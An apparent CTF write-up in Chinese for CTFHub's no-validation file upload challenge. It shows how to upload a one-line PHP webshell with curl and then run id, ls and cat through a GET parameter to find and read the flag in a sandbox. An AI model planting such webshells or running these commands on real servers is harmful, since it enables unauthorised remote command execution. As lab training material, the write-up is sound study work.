---
layout: post
title: CTFHub文件上传无验证Writeup
date: "2026-11-29 13:30:00 +0800"
categories: [CTF, CTFHub, Web]
tags: [ctfhub, upload, web]
---

## 一、学习环境

- 靶机：CTFHub技能树文件上传无验证
- 地址：http://challenge-53b2ad720924673d.sandbox.ctfhub.com:10800
- 本地环境：OWASP BWA，192.168.216.129

## 二、题目信息

- 平台：CTFHub
- 题型：Web，文件上传
- 考点：无过滤上传、php木马、命令执行

## 三、解题思路

页面只有一个上传框，服务端对文件名和类型都不检查，直接把php文件传上去，访问就能执行。

思路很简单：传一个一句话木马，用GET参数执行命令，先ls找出flag文件，再cat出来。

flag文件名是随机数字，不能猜，必须先列目录。

## 四、解题步骤

1、看表单字段。页面里是`name="file"`的multipart上传。

2、传马。用curl直接POST：

```
curl -F "file=@shell.php" -F "submit=Submit" http://靶机/
```

shell.php的内容是`<?php system($_GET["c"]); ?>`。

3、回显里给出相对路径，形如upload/shell.php。

4、执行命令确认权限：

```
http://靶机/upload/shell.php?c=id
```

返回uid=33(www-data)。

5、列目录找flag：

```
http://靶机/upload/shell.php?c=ls /var/www/html
```

看到flag开头加随机数字的php文件。

6、读文件：

```
http://靶机/upload/shell.php?c=cat /var/www/html/flag_数字.php
```

内容里带ctfhub{...}，提交即可。

## 五、踩坑记录

**坑一：找不到flag**

现象：`cat /flag`是空的。

原因：flag不在根目录，而是放在网站根目录下，文件名随机。

解决：先ls网站根目录，找到带flag字样的文件再cat。

**坑二：curl上传失败**

现象：命令返回空，提示read error getting mime data。

原因：本地文件路径没被正确读取。

解决：把文件内容用管道送进curl，用`-F "file=@-;filename=shell.php"`从标准输入上传。

**坑三：传上去但访问404**

现象：shell.php返回找不到。

原因：上传目录不是网站根，路径少了upload这一层。

解决：按回显给的相对路径拼接完整地址。

## 六、问题与解答

**问：为什么php文件能直接执行。**

答：服务器装了php模块，只要扩展名是php，请求进来就交给php解析器，文件里的代码就被执行。

**问：一句话木马是什么。**

答：一行php代码，把用户传入的参数交给system执行，等于给了一个远程命令行。

**问：为什么要先ls。**

答：flag文件名是随机生成的，只有列目录才能知道确切名字。

## 七、总结

1、无验证上传是文件上传里最基础的一道，先拿到shell再谈其他。
2、拿shell之后第一件事是确认权限和路径。
3、flag位置不固定，先找再读。
4、命令行上传失败时，改用标准输入传文件，绕开路径问题。
